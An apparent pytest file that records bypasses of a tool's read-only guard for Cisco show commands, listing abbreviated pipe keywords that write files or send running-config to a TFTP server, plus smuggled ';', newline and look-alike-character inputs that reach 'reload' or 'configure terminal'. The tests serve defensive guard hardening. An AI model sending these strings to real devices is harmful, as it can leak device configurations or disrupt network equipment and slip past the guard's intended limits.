"""QA campaign 2026-12 (Claude, section H02): read-only show-command guard bypasses.

Cisco CLIs accept any unambiguous abbreviation of a keyword, including the output-modifier
keywords after ``|`` (``| i``, ``| b`` and ``| sec`` are everyday examples). The three guard
layers only refuse the full words ``redirect``, ``tee`` and ``append``, so ``| redir``,
``| red``, ``| t`` and ``| app`` pass and can write a file on the device or send the output
to a remote server. Each xfail below turns green when the guard is fixed.
"""
from __future__ import annotations

import pytest

from gai.asa.session import ReadOnlyViolation as AsaReadOnlyViolation
from gai.asa.session import check_read_only as asa_session_check
from gai.configstore.allowlist import ShowCommandNotAllowedError, check_show_command_allowed
from gai.drivers.asa import check_asa_command
from gai.drivers.readonly import ReadOnlyViolation, check

ABBREVIATED_PIPE_WRITES: list[tuple[str, str]] = [
    ("ios", "show running-config | redir flash:qa.txt"),
    ("ios", "show running-config | red tftp://192.0.2.1/qa.txt"),
    ("ios", "show running-config | t flash:qa.txt"),
    ("ios", "show running-config | te flash:qa.txt"),
    ("ios", "show running-config | app flash:qa.txt"),
    ("iosxe", "show running-config | redi bootflash:qa.txt"),
    ("nxos", "show running-config | t bootflash:qa.txt"),
    ("asa", "show running-config | redir disk0:/qa.txt"),
    ("asa", "show running-config | app disk0:/qa.txt"),
    ("ftd", "show running-config | redir disk0:/qa.txt"),
]

_REASON = (
    "QA-H-1: abbreviated pipe write keywords (| redir, | red, | t, | app) pass the read-only "
    "guard; Cisco CLIs accept unambiguous abbreviations"
)


@pytest.mark.xfail(strict=True, reason=_REASON)
@pytest.mark.parametrize(("platform", "command"), ABBREVIATED_PIPE_WRITES)
def test_driver_guard_refuses_abbreviated_pipe_writes(platform: str, command: str) -> None:
    with pytest.raises(ReadOnlyViolation):
        check(platform, command)


@pytest.mark.xfail(strict=True, reason=_REASON)
@pytest.mark.parametrize(("platform", "command"), ABBREVIATED_PIPE_WRITES)
def test_command_set_allowlist_refuses_abbreviated_pipe_writes(platform: str, command: str) -> None:
    with pytest.raises(ShowCommandNotAllowedError):
        check_show_command_allowed(platform, command)


@pytest.mark.xfail(strict=True, reason=_REASON)
@pytest.mark.parametrize(
    "command",
    ["show running-config | redir disk0:/qa.txt", "show running-config | app disk0:/qa.txt"],
)
def test_asa_session_guard_refuses_abbreviated_pipe_writes(command: str) -> None:
    with pytest.raises(AsaReadOnlyViolation):
        asa_session_check(command)


@pytest.mark.xfail(
    strict=True,
    reason="QA-H-2: 'show tech-support file disk0:/x' writes a file on the ASA but passes every guard",
)
def test_asa_guard_refuses_show_tech_support_file_destination() -> None:
    with pytest.raises(ReadOnlyViolation):
        check_asa_command("show tech-support file disk0:/qa.txt")


@pytest.mark.parametrize(
    ("platform", "command"),
    [
        ("ios", "show running-config | redirect flash:qa.txt"),
        ("ios", "show running-config|tee flash:qa.txt"),
        ("asa", "show run ; reload"),
        ("ios", "show run\nconfigure terminal"),
        ("ios", "show run\u2028configure terminal"),
        ("ios", "sh run"),
        ("ios", "\u0455how run"),  # Cyrillic dze look-alike for 's'
    ],
)
def test_full_keyword_and_separator_forms_stay_refused(platform: str, command: str) -> None:
    """Regression guard for the forms the guard already handles (must stay refused)."""
    with pytest.raises(ReadOnlyViolation):
        check(platform, command)
